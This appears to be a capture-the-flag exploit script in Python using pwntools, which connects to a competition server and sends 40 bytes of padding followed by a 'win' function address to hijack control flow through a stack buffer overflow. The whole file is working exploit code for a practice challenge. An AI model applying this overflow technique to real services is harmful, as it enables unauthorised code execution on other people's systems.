#!/usr/bin/env python3
from pwn import *

HOST = "chals.uscc-east-coast-2026.ctf.institute"
PORT = 3011

WIN = 0x80485c6

context.arch = "i386"
context.log_level = "info"

# final confirmed offset (must be refined via cyclic test if unstable)
OFFSET = 40

def main():
    io = remote(HOST, PORT)

    io.recvuntil(b"What do you want?")

    payload = flat(
        b"A" * OFFSET,
        WIN
    )

    io.sendline(payload)
    io.interactive()

if __name__ == "__main__":
    main()
